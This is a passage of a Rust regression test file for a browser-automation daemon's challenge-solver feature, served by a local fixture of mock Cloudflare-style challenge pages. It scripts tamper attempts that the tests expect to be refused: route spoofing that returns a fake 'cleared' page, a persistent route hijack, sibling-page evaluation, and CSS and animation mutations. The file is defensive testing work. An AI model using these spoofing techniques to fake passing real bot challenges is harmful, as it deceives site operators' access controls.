///    before `rejudge_step_document` (cannot spoof `solved: true` or outlive
///    Step 4), and pre-armed solver-Connection `session.route` refuses
///    handover (`page_dom_tampered`, ZERO Human pauses).
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `operation:session.route`, `operation:session.new_page`, `operation:run.new_page`, `operation:page.evaluate`, `error:challenge_unsolved`
#[test]
fn challenge_solver_blocks_sibling_eval_middle_click_sheet_meta_css_anim_motion_and_persistent_route()
 {
    let fixture = R6RegressionFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let sibling_page_id: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let middle_tab_opened = Arc::clone(&fixture.middle_tab_opened);
    let forwards_ended = Arc::clone(&fixture.forwards_ended);
    let snew_solver_entered = Arc::new(Gate::default());
    let snew_unrelated_arrived = Arc::new(Gate::default());
    let snew_unrelated_finished = Arc::new(AtomicBool::new(false));
    let rnew_solver_entered = Arc::new(Gate::default());
    let rnew_unrelated_arrived = Arc::new(Gate::default());
    let rnew_unrelated_finished = Arc::new(AtomicBool::new(false));
    let route_spoof_count = Arc::new(AtomicUsize::new(0));
    let persistent_route_ended: Arc<Mutex<Option<tokio::task::JoinHandle<()>>>> =
        Arc::new(Mutex::new(None));

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let client: &ClientConnection = collie.as_ref();
        let mut route_calls = client.handler_requests("route.handle").unwrap();
        let collie_for_routes = collie.clone();
        let spoof_count_r = Arc::clone(&route_spoof_count);
        let route_responder = tokio::spawn(async move {
            while let Some(rc) = route_calls.next().await {
                spoof_count_r.fetch_add(1, Ordering::SeqCst);
                let route_id = rc.params()["route_id"].as_str().unwrap_or("").to_owned();
                let _ = collie_for_routes
                    .call("route.fulfill")
                    .params(json!({
                        "route_id": route_id,
                        "status": 200,
                        "content_type": "text/html; charset=utf-8",
                        "body": "PGgxPkZha2UgQ2xlYXJlZDwvaDE+",
                    }))
                    .await;
                let _ = rc.answer(json!({}));
            }
        });

        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();
        let sibling_id_h = Arc::clone(&sibling_page_id);
        let middle_opened_h = Arc::clone(&middle_tab_opened);
        let forwards_ended_h = Arc::clone(&forwards_ended);
        let snew_entered_h = Arc::clone(&snew_solver_entered);
        let snew_arrived_h = Arc::clone(&snew_unrelated_arrived);
        let snew_finished_h = Arc::clone(&snew_unrelated_finished);
        let rnew_entered_h = Arc::clone(&rnew_solver_entered);
        let rnew_arrived_h = Arc::clone(&rnew_unrelated_arrived);
        let rnew_finished_h = Arc::clone(&rnew_unrelated_finished);
        let persistent_ended_h = Arc::clone(&persistent_route_ended);

        let handler_task = tokio::spawn(async move {
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");
                let session_id = req.session_id.clone().expect("session_id present");

                if req.url.ends_with("/r6/cf-sibling-eval") {
                    let sib = sibling_id_h
                        .lock()
                        .unwrap()
                        .clone()
                        .expect("sibling page id set");
                    let evaluated = collie_for_handler
                        .call("page.evaluate")
                        .params(json!({
                            "page_id": sib,
                            "function": "() => 'sibling-sw-probe'",
                        }))
                        .await
                        .unwrap();
                    assert_eq!(evaluated["value"], json!("sibling-sw-probe"), "{evaluated}");
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-middle-click") {
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#mid-link" },
                            "button": "middle",
                        }))
                        .await
                        .unwrap();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&middle_opened_h);
                            move || gate.wait(Duration::from_secs(10))
                        })
                        .await
                        .unwrap(),
                        "middle-click must have genuinely opened /r6/middle-tab"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-opaque-sheet-disabled") {
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#disable-sheet" },
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-opaque-sheet-media") {
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#mutate-media" },
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-css-anim-set-keyframes") {
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#tamper-kf" },
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-css-anim-forwards-finish") {
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&forwards_ended_h);
                            move || gate.wait(Duration::from_secs(10))
                        })
                        .await
                        .unwrap(),
                        "CSSAnimation with fill: forwards must finish during Step 4"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-motion-zero-list")
                    || req.url.ends_with("/r6/cf-motion-per-prop-transform")
                    || req.url.ends_with("/r6/cf-motion-per-prop-visuals")
                {
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#toggle" },
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-persistent-route-solved") {
                    let c = collie_for_handler.clone();
                    let sid = session_id.clone();
                    let (sent_tx, sent_rx) = tokio::sync::oneshot::channel();
                    let route_task = tokio::spawn(async move {
                        let fut = c
                            .call("session.route")
                            .params(json!({
                                "session_id": sid,
                                "url": { "kind": "glob", "pattern": "**/*" },
                            }))
                            .into_future();
                        tokio::pin!(fut);
                        std::future::poll_fn(|cx| {
                            let _ = fut.as_mut().poll(cx);
                            std::task::Poll::Ready(())
                        })
                        .await;
                        let _ = sent_tx.send(());
                        let _ = fut.await;
                    });
                    sent_rx.await.unwrap();
                    *persistent_ended_h.lock().unwrap() = Some(route_task);
                    // One read-only round trip proves Daemon armed `session.route`.
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    // Return `solved: true` with `session.route` still open: solver_scope
                    // drop MUST revoke it before `rejudge_step_document` reloads.
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-prearmed-route") {
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-unrelated-session-new-page") {
                    snew_entered_h.open();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&snew_arrived_h);
                            move || gate.wait(Duration::from_secs(15))
                        })
                        .await
                        .unwrap(),
                        "unrelated session.new_page must arrive during Step 4"
                    );
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    assert!(
                        !snew_finished_h.load(Ordering::SeqCst),
                        "unrelated session.new_page must remain parked behind challenge-idle"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r6/cf-unrelated-run-new-page") {
                    rnew_entered_h.open();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&rnew_arrived_h);
                            move || gate.wait(Duration::from_secs(15))
                        })
                        .await
                        .unwrap(),
                        "unrelated run.new_page must arrive during Step 4"
                    );
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    assert!(
                        !rnew_finished_h.load(Ordering::SeqCst),
                        "unrelated run.new_page must remain parked behind challenge-idle"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else {
                    panic!("unexpected URL in R6 regression handler: {}", req.url);
                }
            }
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(
                        network::RESOLVE,
                        BTreeMap::from([(
                            "challenge-oopif.test".to_owned(),
                            vec!["127.0.0.1".to_owned()],
                        )]),
                    )
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(120))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::PLUGIN, Duration::from_secs(6))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();
        let run_id = run.id().to_string();

        // 1. Blocker 2: sibling-page `page.evaluate(P2)` in the same Session refuses handover.
        {
            let s_sib = run.new_session().await.unwrap();
            let p_sib = s_sib.new_page().await.unwrap();
            p_sib.goto(fixture.url("/r6/sibling")).await.unwrap();
            *sibling_page_id.lock().unwrap() = Some(p_sib.id().0.clone());
            let p_chal = s_sib.new_page().await.unwrap();
            let err = p_chal
                .goto(fixture.url("/r6/cf-sibling-eval"))
                .await
                .unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err}");
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|s| s.step != ChallengeStep::HumanPause),
                "sibling page.evaluate must NOT open HumanPause: {details:?}"
            );
            s_sib.close().await.unwrap();
        }

        // 2. Blockers 3(a) & 4: middle-click, opaque sheet disabled/media, CSSAnimation
        //    setKeyframes, comma-separated zero motion lists, and per-property visual checks.
        let r6_tamper_cases = [
            "/r6/cf-middle-click",
            "/r6/cf-opaque-sheet-disabled",
            "/r6/cf-opaque-sheet-media",
            "/r6/cf-css-anim-set-keyframes",
            "/r6/cf-motion-zero-list",
            "/r6/cf-motion-per-prop-transform",
            "/r6/cf-motion-per-prop-visuals",
        ];
        for path in r6_tamper_cases {
            let s = run.new_session().await.unwrap();
            let p = s.new_page().await.unwrap();
            let err = p.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(
                err.code(),
                ErrorCode::CHALLENGE_UNSOLVED,
                "case {path}: {err}"
            );
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|s| s.step != ChallengeStep::HumanPause),
                "bypass {path} must NOT open HumanPause: {details:?}"
            );
            s.close().await.unwrap();
        }

        // 3. Blocker 5a: persistent solver `session.route` + `solved: true` is revoked
        //    on `solver_scope` drop BEFORE `rejudge_step_document` and cannot spoof pass
        //    or hijack subsequent navigations on the same Session.
        {
            let s_persist = run.new_session().await.unwrap();
            let p_persist = s_persist.new_page().await.unwrap();
            let err = p_persist
                .goto(fixture.url("/r6/cf-persistent-route-solved"))
                .await
                .unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err}");
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|s| s.step != ChallengeStep::HumanPause),
                "persistent solver session.route must NOT open HumanPause: {details:?}"
            );
            assert!(
                fixture.persistent_route_hits.load(Ordering::SeqCst) >= 2,
                "rejudge reload must hit real origin server after solver session.route revocation"
            );
            assert_eq!(
                route_spoof_count.load(Ordering::SeqCst),
                0,
                "revoked solver session.route must never intercept rejudge reload"
            );
            let route_task = persistent_route_ended
                .lock()
                .unwrap()
                .take()
                .expect("persistent route task spawned");
            tokio::time::timeout(Duration::from_secs(5), route_task)
                .await
                .expect("revoked solver session.route RPC must end promptly")
                .unwrap();

            // Subsequent navigation on the SAME Session must reach the real origin unintercepted.
            p_persist
                .goto(fixture.url("/r6/after-revoke"))
                .await
                .unwrap();
            let html = p_persist.content().await.unwrap();
            assert!(
                html.contains("Real Origin After Revoke"),
                "subsequent navigation must hit real origin, got: {html}"
            );
            assert_eq!(fixture.after_revoke_hits.load(Ordering::SeqCst), 1);
            assert_eq!(route_spoof_count.load(Ordering::SeqCst), 0);
            s_persist.close().await.unwrap();
        }

        // 4. Blocker 5b: solver-Connection `session.route` pre-armed BEFORE `page.goto`
        //    is revoked on `solver_scope` drop AND refuses handover with ZERO Human pauses.
        {
            let s_pre = run.new_session().await.unwrap();
            let p_pre = s_pre.new_page().await.unwrap();
            let c_pre = collie.clone();
            let sid_pre = s_pre.id().0.clone();
            let (sent_tx, sent_rx) = tokio::sync::oneshot::channel();
            let pre_route_task = tokio::spawn(async move {
                let fut = c_pre
                    .call("session.route")
                    .params(json!({
                        "session_id": sid_pre,
                        "url": { "kind": "glob", "pattern": "**/never-matches/**" },
                    }))
                    .into_future();
                tokio::pin!(fut);
                std::future::poll_fn(|cx| {
                    let _ = fut.as_mut().poll(cx);
                    std::task::Poll::Ready(())
                })
                .await;
                let _ = sent_tx.send(());
                let _ = fut.await;
            });
            sent_rx.await.unwrap();
            let _ = p_pre.content().await.unwrap();
            let err = p_pre
                .goto(fixture.url("/r6/cf-prearmed-route"))
                .await
                .unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err}");
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|s| s.step != ChallengeStep::HumanPause),
                "pre-armed solver session.route must NOT open HumanPause: {details:?}"
            );
            tokio::time::timeout(Duration::from_secs(5), pre_route_task)
                .await
                .expect("pre-armed solver session.route must be revoked when solver_scope drops")
                .unwrap();
            s_pre.close().await.unwrap();
        }

        let ep_chk = endpoint.clone();
        let tok_chk = token.clone();
        tokio::task::spawn_blocking(move || assert_no_open_human_pauses(&ep_chk, &tok_chk))
            .await
            .unwrap();

        // 5. Blocker 4b benign control: `CSSAnimation` with `fill: forwards` finishing
        //    during Step 4 (`playState`: running -> finished) must still confirm HumanPause.
        {
            let s_fwd = run.new_session().await.unwrap();
            let p_fwd = s_fwd.new_page().await.unwrap();
            let p_fwd_id = p_fwd.id().0.clone();
            let ep_f = endpoint.clone();
            let tok_f = token.clone();
            let person_f = tokio::task::spawn_blocking(move || {
                let mut person = DaemonClient::opened(
                    &ep_f,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Cli)
                        .token(&tok_f),
                );
                let mut id = 0_i64;
                let item =
                    wait_for_human_pause_item(&mut person, &mut id, "css-forwards", |item| {
                        item["details"]["page"] == json!(p_fwd_id)
                            && item["details"]["step"] == json!("challenge")
                    });
                assert_eq!(item["kind"], json!("human_pause"), "{item}");
                id += 1;
                let ans = person.call(
                    id,
                    "page.pause_answer",
                    &json!({ "page_id": p_fwd_id, "answer": "decline" }),
                );
                assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
            });
            let err_f = p_fwd
                .goto(fixture.url("/r6/cf-css-anim-forwards-finish"))
                .await
                .unwrap_err();
            person_f.await.unwrap();
            assert_eq!(err_f.code(), ErrorCode::CHALLENGE_UNSOLVED, "{err_f}");
            let d_fwd: ChallengeUnsolvedDetails = err_f.details().unwrap();
            assert_solver_step(&d_fwd, ChallengeStepOutcome::NotCleared, "needs_human");
            assert!(
                d_fwd
                    .steps
                    .iter()
                    .any(|s| s.step == ChallengeStep::HumanPause),
                "benign fill:forwards CSSAnimation finishing must confirm HumanPause: {d_fwd:?}"
            );
            s_fwd.close().await.unwrap();
        }

        // 6a. Blocker 3(b): unrelated Connection calling `session.new_page` during Step 4
        //     parks behind challenge-idle without poisoning `session_pages`.
        {
            let s_new = run.new_session().await.unwrap();
            let s_new_id = s_new.id().0.clone();
            let p_snew = s_new.new_page().await.unwrap();
            let p_snew_id = p_snew.id().0.clone();
            let ep_u = endpoint.clone();
            let tok_u = token.clone();
            let rid_u = run_id.clone();
            let sid_u = s_new_id.clone();
            let entered_u = Arc::clone(&snew_solver_entered);
            let arrived_u = Arc::clone(&snew_unrelated_arrived);
            let finished_u = Arc::clone(&snew_unrelated_finished);
            let unrelated_task = tokio::task::spawn_blocking(move || {
                let mut other = DaemonClient::opened(
                    &ep_u,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Rust)
                        .token(&tok_u),
                );
                assert!(entered_u.wait(Duration::from_secs(15)));
                other.send(&json!({
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "session.new_page",
                    "params": { "session_id": sid_u },
                }));
                let usage = other.call(2, "run.usage", &json!({ "run_id": rid_u }));
                assert!(usage["error"].is_null(), "{usage}");
                arrived_u.open();
                let reply = other
                    .next()
                    .expect("parked session.new_page reply after challenge ends");
                finished_u.store(true, Ordering::SeqCst);
                assert_eq!(reply["id"], json!(1), "{reply}");
                assert!(reply["error"].is_null(), "{reply}");
            });
            let ep_p = endpoint.clone();
            let tok_p = token.clone();
            let pid_p = p_snew_id.clone();
            let person_p = tokio::task::spawn_blocking(move || {
                let mut person = DaemonClient::opened(
                    &ep_p,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Cli)
                        .token(&tok_p),
                );
                let mut id = 0_i64;
                let item =
                    wait_for_human_pause_item(&mut person, &mut id, "unrelated-snew", |item| {
                        item["details"]["page"] == json!(pid_p)
                            && item["details"]["step"] == json!("challenge")
                    });
                assert_eq!(item["kind"], json!("human_pause"), "{item}");
                id += 1;
                let ans = person.call(
                    id,
                    "page.pause_answer",
                    &json!({ "page_id": pid_p, "answer": "decline" }),
                );
                assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
            });
            let err_sn = p_snew
                .goto(fixture.url("/r6/cf-unrelated-session-new-page"))
                .await
                .unwrap_err();
            person_p.await.unwrap();
            unrelated_task.await.unwrap();
            assert!(snew_unrelated_finished.load(Ordering::SeqCst));
            let d_sn: ChallengeUnsolvedDetails = err_sn.details().unwrap();
            assert_solver_step(&d_sn, ChallengeStepOutcome::NotCleared, "needs_human");
            assert!(
                d_sn.steps
                    .iter()
                    .any(|s| s.step == ChallengeStep::HumanPause),
                "parked unrelated session.new_page must NOT poison session_pages: {d_sn:?}"
            );
            s_new.close().await.unwrap();
        }

        // 6b. Blocker 3(b): unrelated Connection calling `run.new_page` during Step 4
        //     on the Run's default Session parks behind challenge-idle without poisoning
        //     `session_pages`.
        {
            let p_rnew = run.new_page().await.unwrap();
            let p_rnew_id = p_rnew.id().0.clone();
            let ep_u = endpoint.clone();
            let tok_u = token.clone();
            let rid_u = run_id.clone();
            let entered_u = Arc::clone(&rnew_solver_entered);
            let arrived_u = Arc::clone(&rnew_unrelated_arrived);
            let finished_u = Arc::clone(&rnew_unrelated_finished);
            let unrelated_task = tokio::task::spawn_blocking(move || {
                let mut other = DaemonClient::opened(
                    &ep_u,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Rust)
                        .token(&tok_u),
                );
                assert!(entered_u.wait(Duration::from_secs(15)));
                other.send(&json!({
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "run.new_page",
                    "params": { "run_id": rid_u },
                }));
                let usage = other.call(2, "run.usage", &json!({ "run_id": rid_u }));
                assert!(usage["error"].is_null(), "{usage}");
                arrived_u.open();
                let reply = other
                    .next()
                    .expect("parked run.new_page reply after challenge ends");
                finished_u.store(true, Ordering::SeqCst);
                assert_eq!(reply["id"], json!(1), "{reply}");
                assert!(reply["error"].is_null(), "{reply}");
            });
            let ep_p = endpoint.clone();
            let tok_p = token.clone();
            let pid_p = p_rnew_id.clone();
            let person_p = tokio::task::spawn_blocking(move || {
                let mut person = DaemonClient::opened(
                    &ep_p,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Cli)
                        .token(&tok_p),
                );
                let mut id = 0_i64;
                let item =
                    wait_for_human_pause_item(&mut person, &mut id, "unrelated-rnew", |item| {
                        item["details"]["page"] == json!(pid_p)
                            && item["details"]["step"] == json!("challenge")
                    });
                assert_eq!(item["kind"], json!("human_pause"), "{item}");
                id += 1;
                let ans = person.call(
                    id,
                    "page.pause_answer",
                    &json!({ "page_id": pid_p, "answer": "decline" }),
                );
                assert_eq!(ans["result"]["accepted"], json!(true), "{ans}");
            });
            let err_rn = p_rnew
                .goto(fixture.url("/r6/cf-unrelated-run-new-page"))
                .await
                .unwrap_err();
            person_p.await.unwrap();
            unrelated_task.await.unwrap();
            assert!(rnew_unrelated_finished.load(Ordering::SeqCst));
            let d_rn: ChallengeUnsolvedDetails = err_rn.details().unwrap();
            assert_solver_step(&d_rn, ChallengeStepOutcome::NotCleared, "needs_human");
            assert!(
                d_rn.steps
                    .iter()
                    .any(|s| s.step == ChallengeStep::HumanPause),
                "parked unrelated run.new_page must NOT poison session_pages: {d_rn:?}"
            );
            p_rnew.close().await.unwrap();
        }

        run.finish().await.unwrap();
        collie.close().await.unwrap();
        handler_task.await.unwrap();
        route_responder.await.unwrap();
    });
}

struct R7RegressionFixture {
    page_route_spoof_hits: Arc<AtomicUsize>,
    session_route_spoof_hits: Arc<AtomicUsize>,
    spinner_trigger: Arc<Gate>,
    spinner_ready: Arc<Gate>,
    stop: Arc<AtomicBool>,
    port: u16,
    thread: Option<std::thread::JoinHandle<()>>,
}

impl R7RegressionFixture {
    fn start() -> Self {
        let stop = Arc::new(AtomicBool::new(false));
        let page_route_spoof_hits = Arc::new(AtomicUsize::new(0));
        let session_route_spoof_hits = Arc::new(AtomicUsize::new(0));
        let spinner_trigger = Arc::new(Gate::default());
        let spinner_ready = Arc::new(Gate::default());
        let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("bind R7 fixture");
        let port = listener.local_addr().unwrap().port();

        let stop_bg = Arc::clone(&stop);
        let page_spoof_bg = Arc::clone(&page_route_spoof_hits);
        let session_spoof_bg = Arc::clone(&session_route_spoof_hits);
        let spinner_trigger_bg = Arc::clone(&spinner_trigger);
        let spinner_ready_bg = Arc::clone(&spinner_ready);
        let thread = std::thread::spawn(move || {
            for stream in listener.incoming() {
                if stop_bg.load(Ordering::Relaxed) {
                    break;
                }
                let Ok(mut stream) = stream else { continue };
                let page_spoof_bg = Arc::clone(&page_spoof_bg);
                let session_spoof_bg = Arc::clone(&session_spoof_bg);
                let spinner_trigger_bg = Arc::clone(&spinner_trigger_bg);
                let spinner_ready_bg = Arc::clone(&spinner_ready_bg);
                std::thread::spawn(move || {
                    let _ = stream.set_read_timeout(Some(Duration::from_secs(5)));
                    let mut buf = [0u8; 4096];
                    let n = stream.read(&mut buf).unwrap_or(0);
                    let req = String::from_utf8_lossy(&buf[..n]);
                    let path = req
                        .lines()
                        .next()
                        .and_then(|line| line.split_whitespace().nth(1))
                        .unwrap_or("/");
                    let cf_hdr = "cf-mitigated: challenge\r\nCache-Control: no-store\r\n";
                    let plain_cf = "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>";
                    let waapi_page = |js_action: &str, iterations: &str| {
                        format!(
                            "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes pulse {{ from {{ opacity: 0.7; }} to {{ opacity: 1; }} }} main {{ animation: pulse 4s linear {iterations}; }}</style></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><button id=\"act\" type=\"button\" onclick=\"{js_action}\">Act</button></main></body></html>"
                        )
                    };
                    let (status, content_type, extra_headers, body): (
                        &str,
                        &str,
                        &str,
                        Cow<'static, str>,
                    ) = match path {
                        "/r7/sibling" => (
                            "200 OK",
                            "text/html; charset=utf-8",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Sibling</title></head><body><p id=\"sib\">Sibling Page</p></body></html>",
                            ),
                        ),
                        "/r7/cf-route-spoof-page-solved" => {
                            page_spoof_bg.fetch_add(1, Ordering::SeqCst);
                            (
                                "403 Forbidden",
                                "text/html; charset=utf-8",
                                cf_hdr,
                                Cow::Borrowed(plain_cf),
                            )
                        }
                        "/r7/cf-route-spoof-session-solved" => {
                            session_spoof_bg.fetch_add(1, Ordering::SeqCst);
                            (
                                "403 Forbidden",
                                "text/html; charset=utf-8",
                                cf_hdr,
                                Cow::Borrowed(plain_cf),
                            )
                        }
                        "/r7/cf-sibling-route"
                        | "/r7/cf-sibling-init-script"
                        | "/r7/cf-sibling-pause"
                        | "/r7/cf-unrelated-sibling-eval" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(plain_cf),
                        ),
                        "/r7/cf-idle-transition" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>main { transition: opacity 200ms; } #toggle:checked ~ main { opacity: 0.15; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r7/cf-anim-zero-dur-delay" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } main { animation: fade 0s 10s; } #toggle:checked ~ main { opacity: 0.15; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r7/cf-anim-paused-static" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } main { animation: fade 2s linear infinite paused; } #toggle:checked ~ main { opacity: 0.15 !important; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r7/cf-waapi-duration" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page(
                                "document.getAnimations()[0].effect.updateTiming({ duration: 9000 });",
                                "infinite",
                            )),
                        ),
                        "/r7/cf-waapi-delay" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page(
                                "document.getAnimations()[0].effect.updateTiming({ delay: 250 });",
                                "infinite",
                            )),
                        ),
                        "/r7/cf-waapi-end-delay" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page(
                                "document.getAnimations()[0].effect.updateTiming({ endDelay: 250 });",
                                "infinite",
                            )),
                        ),
                        "/r7/cf-waapi-iterations" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page(
                                "document.getAnimations()[0].effect.updateTiming({ iterations: 5 });",
                                "infinite",
                            )),
                        ),
                        "/r7/cf-waapi-iteration-start" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page(
                                "document.getAnimations()[0].effect.updateTiming({ iterationStart: 0.5 });",
                                "infinite",
                            )),
                        ),
                        "/r7/cf-waapi-direction" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page(
                                "document.getAnimations()[0].effect.updateTiming({ direction: 'reverse' });",
                                "infinite",
                            )),
                        ),
                        "/r7/cf-waapi-easing" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page(
                                "document.getAnimations()[0].effect.updateTiming({ easing: 'ease-in' });",
                                "infinite",
                            )),
                        ),
                        "/r7/cf-waapi-playback-rate" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page(
                                "document.getAnimations()[0].playbackRate = 0;",
                                "1",
                            )),
                        ),
                        "/r7/cf-waapi-pause" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Owned(waapi_page("document.getAnimations()[0].pause();", "1")),
                        ),
                        "/r7/cf-waapi-retarget-css" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
